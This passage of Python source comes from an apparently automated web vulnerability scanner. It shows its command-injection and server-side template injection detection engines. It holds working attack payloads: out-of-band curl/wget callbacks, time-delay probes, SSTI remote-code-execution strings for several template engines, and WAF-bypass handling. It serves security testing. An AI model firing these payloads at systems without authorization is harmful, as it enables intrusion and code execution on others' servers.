        if _oob is not None:
            return _oob

        return _confirmed

    @staticmethod
    def _tool_origin(url: str) -> str:
        """提取 scheme://netloc（小写），用于同源比对。"""
        try:
            from urllib.parse import urlsplit
            _p = urlsplit(str(url or '').strip())
            return f'{_p.scheme.lower()}://{_p.netloc.lower()}'
        except Exception:
            return ''

    def _apply_tool_backing_cmdi(self, finding: Dict, target: str = '') -> Dict:
        """给命令注入 CMD 执行行补 nuclei 模板出处（模式C：只背书、不替代）。

        2026-11-23 有限接线 header-command-injection（http/fuzzing/，critical，CVE 线）：
        · 语义错位：模板注入通道=请求头（clusterbomb 7650 请求），引擎通道=query 参数
          ⇒ 参数级/端点级都不成立，只能按「同 origin + 同命令执行汇点」对齐；
        · 汇点互证：模板 matcher 要求 uid=+gid=+groups= 回显，引擎 _CMD_EXEC_SIGNS
          的 uid=/gid=/root:x:0:0 token 完全重叠 ⇒ evidence 含汇点 token 才背书；
        · scope 显式标注 cross-vector-same-sink（不得说成同一端点/同一参数）；
        · 时间盲注/疑似行（sleep/长度差分）≠ 回显命令输出 ⇒ 不背书；
        · 只补出处：不改 severity / type / confidence，不新增条目，零网络请求。
        """
        if not isinstance(finding, dict) or not finding:
            return finding
        _ftype = str(finding.get('type') or '')
        if not _ftype.startswith(self._TOOL_BACKING_TYPE_PREFIX):
            return finding
        _evidence = str(finding.get('evidence') or '').lower()
        if not any(tok in _evidence for tok in self._TOOL_BACKING_SINK_TOKENS):
            return finding
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(
                target or str(finding.get('url') or ''),
                template_any=self.NUCLEI_TEMPLATE_IDS,
                require_slices=self.NUCLEI_REQUIRED_SLICES,
                type_prefix='Nuclei',
                source='nuclei',
            )
        except Exception as e:
            self.log_debug(f'命令注入工具背书查询失败: {e}')
            return finding
        if not _hits:
            return finding
        _engine_origin = self._tool_origin(str(finding.get('url') or ''))
        for _h in _hits:
            _tid = str(_h.get('template_id') or '').strip()
            _hit_origin = self._tool_origin(str(_h.get('url') or '') or str(_h.get('parameter') or ''))
            if not _tid or not _engine_origin or _hit_origin != _engine_origin:
                continue
            finding['judged_by'] = 'tool:nuclei'
            finding['template_id'] = _tid
            finding['tool_severity'] = _h.get('severity')
            finding['tool_endorsement_scope'] = self._TOOL_BACKING_SCOPE
            finding['evidence'] = str(finding.get('evidence') or '') + (
                f"；工具模板 {_tid} 独立命中同一命令执行汇点（模板档位 {_h.get('severity')}，"
                '同主机、注入向量不同（模板=请求头/引擎=参数））'
            )
            return finding
        return finding

    #: Why must this layer be present (field test on 2026-10-28): The original criterion `if has_diff:`
    _CMD_EXEC_SIGNS = (
        "uid=0(", "uid=33(", "uid=1000(", "uid=", "gid=", "groups=",
        # `ls -la` / `dir`
        "total 0", "drwxr-xr-x", "-rw-r--r--", "Directory of C:\\",
        "Volume in drive", "Volume Serial Number",
        # `whoami` / `hostname` / `pwd`
        "nt authority\\", "root:x:0:0",
        "daemon:/usr/sbin", "nobody:/nonexistent",
        # Windows `ver`
        "Microsoft Windows [Version",
        "/bin/bash", "/bin/sh", "/usr/bin/",
        # `uname -a`
        "GNU/Linux", "Darwin Kernel Version",
    )

    def _cmd_exec_evidence(self, attack_text: str, payload: str) -> str:
        """判断命令注入是否留下**命令执行回显**（而非单纯长度变化）。

        返回命中的特征（截断），找不到返回空串。

        关键：先把 payload 自身从响应里剥掉，避免"payload 含 `/bin/` 字样"
        被当成"命令执行回显"（`;id` 这类 payload 本身不含这些词，但
        `file:///bin/sh` 之类会）。
        """
        body = str(attack_text or "")
        if not body:
            return ""
        try:
            stripped = self.strip_payload_reflection(body, payload)
        except Exception:  # noqa: BLE001 - Use the original text if the disassociation fails
            stripped = body
        low = str(stripped or "").lower()
        if not low:
            return ""
        for sign in self._CMD_EXEC_SIGNS:
            if sign.lower() in low:
                return sign[:60]
        return ""

    async def _try_oob_blind_confirm(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        budget_left: float,
        oob_slots: int = _OOB_RESERVE_SLOTS,
    ) -> Optional[Dict]:
        """带外回环确认盲打命令注入（带内无回显/无延迟差时的唯一可用信号）。

        fail-closed：
          1) 剩余预算不足（< _BUDGET_MIN_OOB_S）→ 直接放弃，不发任何请求；
          2) 没有可用的带外通道（本地回环未启用且远端 provider 不可用）→ 放弃；
          3) 请求额度不足（oob_slots<=0）→ 不发请求直接放弃；
          4) 任何异常 → 吞掉并返回 None，不影响带内已确认结果。
        """
        try:
            if not url or not param:
                return None
            if oob_slots <= 0:
                self.log_debug(f"CMDI 请求额度不足，跳过带外回环 {param}")
                return None
            if budget_left < _BUDGET_MIN_OOB_S:
                self.log_debug(f"预算不足（{budget_left:.1f}s < {_BUDGET_MIN_OOB_S}s），跳过 CMDI 带外回环 {param}")
                return None
            wait_s = int(min(_OOB_MAX_WAIT_S, max(1, budget_left - _BUDGET_RESERVE_S)))
            if wait_s < 3:
                return None
            from vulnclaw.core.oob_channel import maybe_enable_local_oob_for_target
            try:
                maybe_enable_local_oob_for_target(url)
            except Exception:  # noqa: BLE001
                pass
            from .framework_zero_day_engines import _run_oob_scan
            _all_templates = [
                ";curl -s {OBS_HTTP}",
                "|curl -s {OBS_HTTP}",
                "&& wget -q -O- {OBS_HTTP}",
                "`curl -s {OBS_HTTP}`",
            ]
            if oob_slots >= 2 and len(_all_templates) >= 2:
                templates = [_all_templates[0], _all_templates[-1]]
            else:
                templates = _all_templates[:max(0, oob_slots)]
            return await _run_oob_scan(
                "cmdi",
                url,
                param,
                parsed_query,
                session,
                templates,
                "命令注入",
                "带内判定未命中（无回显/无延迟差），经带外回环观察到目标服务器主动请求 OOB 探针地址，确认命令参数被执行",
                "改用白名单参数校验/禁用 shell 拼接；对外部输入使用参数化调用而非字符串拼接命令",
                oob_wait=wait_s,
            )
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"CMDI 带外回环确认异常 {param}: {e}")
            return None

    async def _verify_time_based_cmdi(
        self,
        payload: str,
        url: str,
        param: str,
        parsed_query: str,
        session,
        compliant: bool,
        deadline: Optional[float] = None,
    ):
        """A5 时间盲注 A/B 复核：延时 payload 连续两次都慢、且 sleep 0 对照明显更快，
        才认定是真实命令延时（time_verified），排除网络抖动导致的单次超时误报。
        返回 (是否实锤, 两次延时秒数列表, 对照秒数)。

        2026-10-21：预算感知 —— 每请求 timeout 按剩余预算收敛
        （min(base_timeout, max(1.0, 剩余预算))）；预算耗尽则不再发起 A/B 请求。
        """
        import time as _time

        if deadline is not None and _budget_remaining(deadline) <= 0:
            self.log_debug(f"命令注入 A/B 复核预算耗尽（{param}），跳过")
            return False, [], 0.0

        slow_times = []
        for _ in range(2):
            if compliant:
                await asyncio.sleep(0.3)
            t0 = _time.time()
            try:
                await async_get(
                    build_attack_url(url, param, payload, parsed_query),
                    session=session,
                    timeout=_converge_timeout(20, _budget_remaining(deadline)),
                    no_retry=True
                )
            except Exception:  # noqa: BLE001
                pass  # Timeout is also counted as 'slow'
            slow_times.append(_time.time() - t0)

        zero_payload = re.sub(r'(?i)sleep\s+\d+', 'sleep 0', payload)
        if zero_payload == payload:
            zero_payload = re.sub(r'(?i)timeout\s*/t\s+\d+', 'timeout /t 0', payload)
        if compliant:
            await asyncio.sleep(0.3)
        t0 = _time.time()
        try:
            await async_get(
                build_attack_url(url, param, zero_payload, parsed_query),
                session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True
            )
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")
        fast = _time.time() - t0

        verified = (
            all(s > 4 for s in slow_times)
            and fast < 3
            and (sum(slow_times) / 2 - fast) > 3
        )
        return verified, slow_times, fast

    async def _is_cmd_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        cmd_indicators = ['cmd', 'exec', 'command', 'run', 'ping', 'traceroute', 'dig', 'nslookup', 'host', 'shell']
        if any(ind in param.lower() for ind in cmd_indicators):
            return True

        try:
            test_payload = ";echo test"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            if "test" in text:
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    # ------------------------------------------------------------------
    # 族4修复2（2026-12-03, natas16 cmdi_blind MISS）：grep 通配符子串盲注探针。
    # natas16 形态：needle 无引号直进 shell 的 grep -i，字符类通配符生效，
    # 输出是字典行子集（差分可见），但不含 uid=/root:x 等命令输出特征，
    # 带内判据与时间盲注都打不中。判据（纯差分，防误报优先）：
    #   A. 基线无意义词 -> 多行区为空；
    #   B. 字符类探针 -> 多行区行数 >= 阈值且明显多于 A => 通配符被执行。
    # ------------------------------------------------------------------
    _WILDCARD_MIN_LINES = 3

    @staticmethod
    def _pre_block_lines(text: str) -> list:
        m = re.search(r"<pre[^>]*>(.*?)</pre>", text, re.S | re.I)
        seg = m.group(1) if m else text
        return [ln for ln in seg.splitlines() if ln.strip()]

    async def _probe_wildcard_grep(
        self, url: str, param: str, parsed_query: str, session, deadline,
        max_requests: int = _WC_RESERVE_SLOTS,
    ) -> Optional[Dict]:
        base_probe = "zzzqqqwwwx"
        wc_probes = ("[a]", "[e]", "[t]")
        try:
            _spent = 0
            base_url = build_attack_url(url, param, base_probe, parsed_query)
            resp = await async_get(base_url, session=session, timeout=_converge_timeout(10, _budget_remaining(deadline)), no_retry=True)
            _spent += 1
            base_text = resp[1] if isinstance(resp, tuple) else await resp.text()
            base_lines = self._pre_block_lines(base_text)
        except Exception:
            return None
        if len(base_lines) >= self._WILDCARD_MIN_LINES:
            return None
        wc_counts = []
        wc_sample = ""
        if _spent >= max_requests:
            return None
        _wc_left = max_requests - _spent
        for wc in wc_probes:
            try:
                if _wc_left <= 0:
                    return None
                _wc_left -= 1
                wc_url = build_attack_url(url, param, wc, parsed_query)
                r2 = await async_get(wc_url, session=session, timeout=_converge_timeout(10, _budget_remaining(deadline)), no_retry=True)
                wc_text = r2[1] if isinstance(r2, tuple) else await r2.text()
                wc_lines = self._pre_block_lines(wc_text)
            except Exception:
                continue
            wc_counts.append(len(wc_lines))
            if not wc_sample and wc_lines:
                wc_sample = ", ".join(wc_lines[:4])[:200]
            if len(wc_lines) < self._WILDCARD_MIN_LINES:
                return None
        if len(wc_counts) < len(wc_probes):
            return None
        return {
            'url': url,
            'parameter': param,
            'payload': "|".join(wc_probes),
            'type': '命令注入-通配符盲注(grep wildcard)',
            'severity': 'High',
            'engine_confidence': '中',
            'confidence': 'high',
            'evidence': (
                f"通配符差分成立: 基线 {base_probe} 多行区 {len(base_lines)} 行, "
                f"字符类探针 {wc_probes} 各返回 {wc_counts} 行; 样本: {wc_sample}"
            ),
            'cmd_exec': True,
            'wildcard_diff': True,
        }

    def _has_cmd_output(self, text: str, normal_text: str = "", payload: str = "") -> bool:
        """判断响应中是否出现命令输出特征。

        准确率修复（两层防误报）：
        1. 基线对比：indicator 若在正常响应中已存在（如 "httpbin" 含 bin），不算命令输出；
        2. 回显排除：indicator 若出现在被回显的 payload 本身中（参数反射型目标），不算。
        """
        for indicator in self.CMD_OUTPUT_INDICATORS:
            if indicator not in text:
                continue
            if normal_text and indicator in normal_text:
                continue
            if payload and indicator in payload:
                continue
            return True
        return False

    def _extract_cmd_output(self, text: str) -> str:
        patterns = [
            r'uid=\d+\([^)]+\)',
            r'root:.*?:0:0:',
            r'Linux version [^,]+',
            r'Windows NT [\d.]+',
            r'PID\s+USER\s+',
            r'tcp\s+\d+\s+\d+',
            r'Filesystem\s+',
            r'Mem:\s+\d+',
            r'Host Name\s*:\s*[^\n]+',
            r'OS Name\s*:\s*[^\n]+',
        ]

        for pattern in patterns:
            match = re.search(pattern, text, re.I)
            if match:
                return match.group()[:100]

        lines = text.split('\n')
        for line in lines:
            for indicator in self.CMD_OUTPUT_INDICATORS:
                if indicator in line:
                    return line[:100]

        return text[:200]


# ============================================================
# SSTIEngine
# ============================================================
class SSTIEngine(BaseEngine):
    """SSTI 模板注入检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 依赖 L0 反射门禁确认参数值到达模板渲染层后，L1/L2 盲打 payload 匹配、L3 升级 RCE 实锤（注入确认或已暴露引擎签名时）；覆盖 Jinja2/Django/Twig/Freemarker/Smarty 等已知模板引擎签名。
    - cannot_detect: 参数值无回显（L0 反射门禁失败）则直接跳过；纯前端客户端模板注入；自定义模板引擎不在签名覆盖内；加密/压缩响应掩盖特征。
    - 前置条件: 参数值需在实际响应中回显（L0 门禁必过）；目标使用已知模板引擎或签名覆盖范围内。
    """

    name = "ssti"
    description = "SSTI 模板注入检测引擎"

    priority_params = [
        "name", "user", "template", "page", "view", "render",
        "include", "extend", "block", "content", "body",
        "title", "heading", "message", "greeting"
    ]

    ENGINE_SIGNATURES = {
        'Jinja2': ['{{', '{%', 'jinja', 'flask', 'django'],
        'Django': ['{{', '{%', 'django', 'csrf_token'],
        'Twig': ['{{', '{%', 'twig', 'symfony'],
        'Velocity': ['$!', '#set', 'velocity'],
        'Freemarker': ['${', '<#', 'freemarker'],
        'Smarty': ['{$', '{smarty', 'Smarty'],
        'Handlebars': ['{{', 'handlebars'],
        'Mustache': ['{{', 'mustache'],
        'EJS': ['<%=', 'ejs'],
        'Pug': ['#{', 'pug', 'jade'],
        'Nunjucks': ['{{', 'nunjucks'],
        'Thymeleaf': ['${', 'th:', 'thymeleaf'],
        'ERB': ['<%=', 'erb', 'rails'],
        'ASP': ['<%=', 'asp', 'aspx'],
        'Jade': ['#{', 'jade', 'pug'],
        'Mako': ['<%', 'mako', 'template'],
        'Pebble': ['pebble', '{{'],
    }

    L1_PAYLOADS = [
        ("{{7*7}}", "49", "Jinja2/Twig/Nunjucks"),
        ("${7*7}", "49", "Freemarker/Velocity"),
        ("{{7*'7'}}", "7777777", "Jinja2字符串乘法"),
        ("<%= 7*7 %>", "49", "ERB/ASP"),
        ("#{7*7}", "49", "Thymeleaf/Handlebars"),
        ("{{ 7 * 7 }}", "49", "Jinja2带空格"),
        ("{$smarty.now}", "\\d+", "Smarty时间戳"),
        ("{7*7}", "49", "Smarty算术"),
        ("@(7*7)", "49", "Velocity算术"),
        ('${"7"*7}', "7777777", "Mako字符串乘法"),
    ]

    # Match corresponding syntax form by payload prefix; order-sensitive ("{{" must be before "{").
    L1_VERIFY_PAIRS = [
        ("{{", "{{1337*2}}", "2674"),
        ("${", "${1337*2}", "2674"),
        ("<%=", "<%= 1337*2 %>", "2674"),
        ("#{", "#{1337*2}", "2674"),
        ("@(", "@(1337*2)", "2674"),
        ("{", "{1337*2}", "2674"),
    ]

    L2_PAYLOADS = [
        ("{{config}}", "SECRET_KEY", "Flask config"),
        ("{{settings}}", "SECRET_KEY", "Django settings"),
        ("{{app.config}}", "SECRET_KEY", "Flask app.config"),
        ("{{request.application}}", "config", "Flask request"),
        ("{{self.__dict__}}", "_TemplateReference__context", "Jinja2 self"),
        ("{{get_flashed_messages.__globals__}}", "__builtins__", "Flask globals"),
        ("{{url_for.__globals__}}", "current_app", "Flask url_for"),
        ("{{config.items()}}", "SECRET_KEY", "Flask config items"),
        ("{$smarty.version}", "Smarty", "Smarty版本"),
        ("${.lang}", "en", "Freemarker语言"),
        ("${.data_model}", "root", "Freemarker数据模型"),
    ]

    L3_PAYLOADS = [
        # --- Jinja2 / Flask / Django (Python) ---
        ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", "uid=", "Jinja2 RCE(cycler)"),
        ("{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}", "uid=", "Jinja2 RCE(config)"),
        ("{{ ''.__class__.__mro__[1].__subclasses__() }}", "subprocess", "Jinja2 RCE(subclasses)"),
        ("{{ request.application.__self__._get_data_for_json.__globals__['json'].loads }}", "json", "Flask RCE"),
        ("{{ url_for.__globals__.os.popen('id').read() }}", "uid=", "Flask url_for RCE"),
        ("{{ request|attr('application')|attr('\x5f\x5fglobal\x5f\x5f')|attr('os')|attr('popen')('id')|attr('read')() }}", "uid=", "Jinja2 RCE(hex-attr bypass)"),
        ("{{ lipsum.__globals__['os'].popen('id').read() }}", "uid=", "Jinja2 RCE(lipsum)"),
        # --- Twig (PHP / Symfony) ---
        ("{{ ['id']|filter('system') }}", "uid=", "Twig RCE(filter system)"),
        ("{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}", "uid=", "Twig RCE(registerUndefinedFilterCallback)"),
        # --- Mako (Python) ---
        ("${__import__('os').popen('id').read()}", "uid=", "Mako RCE"),
        ("<% import os; print(os.popen('id').read()) %>", "uid=", "Mako RCE(code-block)"),
        # --- ERB / Ruby ---
        ("<%= `id` %>", "uid=", "ERB/Ruby RCE"),
        # --- Smarty (PHP) ---
        ("{php}system('id');{/php}", "uid=", "Smarty RCE(php tag)"),
        # --- Freemarker (Java) ---
        ("${" + '"'.join(["new", "java.lang.ProcessBuilder('id').start()"]) + "}", "ProcessBuilder", "Freemarker RCE"),
        ("${" + '"'.join(["new", "java.lang.Runtime.getRuntime().exec('id')"]) + "}", "Runtime", "Freemarker RCE"),
    ]

    # L0 echo probe (2026-09-15): The premise of SSTI is that 'user input is rendered into the response'.
    L0_PROBE_MARKER = "vcz9q2m7k"

    #: 模式C（只追加不替代，2026-11-22 接线）：nuclei twig-php-ssti 与引擎 L1 是
    #: **同一事实**（算术带内回显：模板送 {{1337*1338}} 期待 1788906，引擎送
    #: {{7*7}} 期待 49，都是“响应体出现表达式计算结果”）。
    #: 覆盖面严格窄于引擎：模板只覆盖 Twig + 固定参数 search_key + 固定路径
    #: /search；引擎覆盖 16 种模板引擎 + L2 配置泄露 + L3 RCE 实锤
    #: ⇒ 只能背书（补工具出处），不能替代（不闭嘴、不改档位、不新增条目）。
    #: dast/vulnerabilities/ssti/ 共 24 个文件需 -dast 才执行，生产链从不传
    #: ⇒ 恒不执行，不作背书。
    NUCLEI_TEMPLATE_IDS = ("twig-php-ssti",)
    NUCLEI_REQUIRED_SLICES = ("severity:critical,high",)
    _TOOL_BACKING_TYPE_PREFIX = "SSTI-L1算术检测"

    @staticmethod
    def _split_matched(matched: str) -> Tuple[str, str]:
        """把 nuclei 的 matched-at 拆成（小写 path, 首个 query 参数名）。"""
        try:
            from urllib.parse import urlsplit, parse_qsl
        except Exception:  # noqa: BLE001 - 解析失败按“非同一事实”处理
            return ("", "")
        try:
            _sp = urlsplit(str(matched or ""))
            _qs = parse_qsl(_sp.query, keep_blank_values=True)
        except Exception:  # noqa: BLE001
            return ("", "")
        _path = (_sp.path or "/").rstrip("/") or "/"
        return (_path.lower(), str(_qs[0][0]) if _qs else "")

    #: 模式C 模板 twig-php-ssti 用的是 Twig 的 {{ }} 语法 ⇒ 只有引擎命中的
    #: **同族载荷**（双大括号家族：Jinja2 / Twig / Nunjucks）才可能同一事实；
    #: Freemarker/Velocity/Smarty/Mako/ERB 等其它语法族不是同一事实（不背书）。
    _TOOL_BACKING_FAMILY_TOKENS = ("Jinja2", "Twig", "Nunjucks")

    def _tool_hit_same_fact(self, hit: Dict, url: str, param: str, engine_label: str) -> bool:
        """工具命中是否与引擎 L1 结论是同一事实（**端点级**：同一路径 + 同族语法）。

        2026-11-22 放宽（审计结论）：twig-php-ssti 恒打 /search?search_key=，
        而引擎的 param 是站点真实参数名 ⇒「参数名相同」在实践中恒不成立
        （事实性死接线）。nuclei 的 url 字段只有 host，路径与参数都在
        matched-at 里（cve_nuclei.py:713-717）⇒ 只能按 matched 归一化后
        按**路径**（同一端点）比对；参数名差异写进证据串，不作为否决条件。
        """
        if not hit:
            return False
        _label = str(engine_label or "")
        if not any(_tok in _label for _tok in self._TOOL_BACKING_FAMILY_TOKENS):
            return False
        _t_path, _t_param = self._split_matched(hit.get("parameter") or hit.get("matched") or "")
        if not _t_path:
            return False
        try:
            from urllib.parse import urlsplit
            _e_path = (urlsplit(str(url or "")).path or "/").rstrip("/") or "/"
        except Exception:  # noqa: BLE001
            return False
        return _t_path == _e_path.lower()

    def _apply_tool_backing_ssti(
        self,
        finding: Optional[Dict],
        url: str,
        param: str,
        target: str = "",
    ) -> Optional[Dict]:
        """模式C背书：twig-php-ssti 独立命中同一事实 ⇒ 给引擎 L1 行补工具出处。

        口径（与 core/tool_judges.py 三态、docs/ENGINE_TOOL_JUDGE_POLICY.md §4.6.2 一致）：
        · 只背书，不替代：不改 severity / type / confidence，不新增工具独有条目；
        · 工具没跑过（None）或没命中同一事实 ⇒ 原样返回（绝不闭嘴）；
        · 零新增网络请求：只读共享命中索引。
        """
        if not finding:
            return finding
        if not str(finding.get("type") or "").startswith(self._TOOL_BACKING_TYPE_PREFIX):
            return finding
        if not finding.get("calc_verified"):
            # 只给引擎自己二次复核过的强证据行背书：避免把弱证据行标成工具结论，
            # 从而脱离 growth/bridges.py 的自研误报抑制账本。
            return finding
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(target or url,
                                  template_any=self.NUCLEI_TEMPLATE_IDS,
                                  require_slices=self.NUCLEI_REQUIRED_SLICES,
                                  type_prefix="Nuclei", source="nuclei")
        except Exception as _tb:  # noqa: BLE001 - 背书失败不得影响引擎结论
            self.log_debug(f"SSTI 工具背书查询失败（忽略）: {_tb}")
            return finding
        for _hit in _hits or []:
            _label = str(finding.get("engine") or finding.get("template_engine") or "")
            if not self._tool_hit_same_fact(_hit, url, param, _label):
                continue
            finding["judged_by"] = str(_hit.get("judged_by") or "tool:nuclei")
            finding["template_id"] = str(_hit.get("template_id") or "twig-php-ssti")
            finding["tool_severity"] = str(_hit.get("severity") or "")
            _t_path2, _t_param2 = self._split_matched(_hit.get("parameter") or _hit.get("matched") or "")
            _param_note = ("同参数" if (_t_param2 and _t_param2 == str(param or ""))
                           else f"模板固定参数 {_t_param2 or '-'}")
            finding["tool_endorsement_scope"] = "same-endpoint"
            finding["evidence"] = (
                str(finding.get("evidence") or "")
                + f"；工具模板 twig-php-ssti 独立命中同一事实（模板档位 {finding['tool_severity']}，"
                  f"同路径 {_param_note} 算术带内回显；引擎参数 {param or '-'}）"
            )
            break
        return finding

    async def _check_reflection_gate(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        normal_text: str = "",
        _deadline: Optional[float] = None,
    ) -> bool:
        """返回 True = 继续 L1/L2；False = 该参数到不了模板渲染层，直接放弃。

        三条放行任一成立：
          ① 探针 marker 原样回显（最强信号：输入确实被渲染）；
          ② 探针 **2xx** 且响应与基线不同（参数确实影响了输出——"渲染了但被转义/
             截断/二次加工"的目标属于此类，旧判据会把它们全部误杀）；
          ③ 探测过程异常（fail-open，保持旧行为）。
        仍拦得住的：任何输入都返回同一张固定页的目标（4xx/5xx 错误页、截断页、
        1MB 静态填充）—— 这正是当初加门禁要省下的 21 发盲打。
        """
        if _budget_remaining(_deadline) <= 0:
            self.log_debug("SSTI L0 门禁预算耗尽，放弃该参数")
            return False
        attack_url = build_attack_url(url, param, self.L0_PROBE_MARKER, parsed_query)
        try:
            # 2026-10-18 P0: Access control probe is an 'Evidence Observation Request', must bypass http_dedup_should_skip.
            # '[REQUEST-DEDUPLICATED]' Sentinel ⇒ status=0 + 36 characters of text ⇒ Access control judged False ⇒
            resp = await async_get(
                attack_url, session=session, no_retry=True, no_dedup=True,
                timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
            )
            _status, text, _ = await _parse_response(resp)
        except Exception:  # noqa: BLE001
            return True
        text = text or ""
        if self.L0_PROBE_MARKER in text:
            return True
        if 200 <= int(_status or 0) < 300 and normal_text:
            if text.strip() != str(normal_text).strip():
                return True
        return False

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        kwargs.get('is_static', False)

        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= _BUDGET_MIN_VIABLE_S:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 SSTI 检测")
            return None

        detected_engines = self._detect_template_engine(normal_text)
        if detected_engines:
            self.log_info(f"检测到模板引擎: {', '.join(detected_engines)}")

        # L0 Access control: probe does not echo → Input cannot reach the rendering layer, SSTI cannot occur, skip L1/L2 brute force
        if not await self._check_reflection_gate(
            url, param, parsed_query, session, normal_text, _deadline=_deadline
        ):
            self.log_debug(f"参数 {param} 值无回显（L0 探针未反射），跳过 SSTI 检测")
            return None

        l1_result = await self._check_l1(
            url, param, normal_resp, normal_text, parsed_query, session, compliant,
            _deadline=_deadline,
        )
        if l1_result:
            l1_result['stage'] = 'L1'
            # 模式C（2026-11-22）：同事实时给 L1 行补工具出处（不改档位、不闭嘴）。
            l1_result = self._apply_tool_backing_ssti(l1_result, url, param, target=str(url))

        l2_result = await self._check_l2(
            url, param, normal_resp, parsed_query, session, compliant,
            _deadline=_deadline,
        )
        if l2_result:
            l2_result['stage'] = 'L2'

        injection_suspected = bool(l1_result or l2_result or detected_engines)
        if injection_suspected and _budget_left() > _BUDGET_MIN_VIABLE_S:
            l3_result = await self._check_l3(
                url, param, normal_resp, parsed_query, session, compliant,
                _deadline=_deadline,
            )
            if l3_result:
                l3_result['stage'] = 'L3'
                l3_result['rce_confirmed'] = True
                l3_result['engine_confidence'] = '高'
                l3_result['confidence'] = 'high'
                return l3_result

        if l1_result:
            return l1_result
        if l2_result:
            return l2_result
        return None

    async def _check_l1(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        normal_text: str,
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        self._ssti_deadline = _deadline
        for payload, expected, engine in self.L1_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L1 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                if status in (403, 406) and len(text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # R16t(2026-12-16): 与 CMDI/SQLi 同源 —— 期望值回显（强证据）命中时，
                # 不再跑正文侧 WAF 签名（弱证据）分支，避免弱证据把强证据 continue 掉。
                _evidence_ready = expected in text and len(text) < 10000
                waf_type = None if _evidence_ready else await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                if expected in text and len(text) < 10000:
                    is_in_template_context = self._is_in_template_context(text, payload)
                    is_in_normal_response = expected in normal_text
                    is_in_html_attr = self._is_in_html_attribute(text, expected)

                    if is_in_template_context and not is_in_html_attr:
                        calc_verified = await self._verify_calc(
                            payload, url, param, parsed_query, session, compliant,
                            _deadline=_deadline,
                        )
                        evidence = (
                            f"响应中出现 '{expected}'（{payload} 的计算结果），且出现在模板上下文中"
                        )
                        if calc_verified:
                            evidence += "；二次复核 {{1337*2}}→2674 同样命中，排除巧合"
                        else:
                            evidence += "；二次复核未命中（可能被过滤或单次巧合），建议人工确认"
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L1算术检测({engine})',
                            'engine_confidence': '高' if calc_verified else '中',
                            'confidence': 'high' if calc_verified else 'medium',
                            'evidence': evidence,
                            'diff_ratio': 0.5,
                            'engine': engine,
                            'context_verified': True,
                            'calc_verified': calc_verified,
                            'template_engine': engine,
                        }
                    elif not is_in_normal_response and len(text) < 500:
                        # P2-7 负例 FP 判别门（2026-12-01，fp_gate）：单次数字巧合不是证据。
                        # 二次复核（1337*2→2674）未命中 ⇒ 引擎自己已认定"可能是无关数字"，
                        # 落 finding 只会把随机 token 撞值类巧合（t28 实证）送进报告。
                        # 复核命中才算模板计算；未命中如实记日志后不产出。
                        calc_verified = await self._verify_calc(
                            payload, url, param, parsed_query, session, compliant,
                            _deadline=_deadline,
                        )
                        if not calc_verified:
                            self.log_debug(f"SSTI-L1 单次巧合（二次复核未命中），尝试下一 payload: {payload}")
                            continue
                        _ev = f"响应中出现 '{expected}'（{payload} 的算术结果），原响应不包含此值"
                        _ev += "；二次复核 {{1337*2}}→2674 同样命中，排除数字巧合"
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L1算术检测({engine})',
                            'severity': 'Medium',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': _ev,
                            'diff_ratio': 0.5,
                            'engine': engine,
                            'calc_verified': True,
                            'context_verified': False,
                        }
                    else:
                        logger.debug(f"⏭️ SSTI L1 疑似误报: {expected} 在原始响应中已存在或出现在HTML属性中")
                        continue

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L1 检测异常: {e}")

        return None

    async def _verify_calc(
        self,
        payload: str,
        url: str,
        param: str,
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> bool:
        """A4 二次复核：用同一语法的不同算式（1337*2→2674）再次请求，
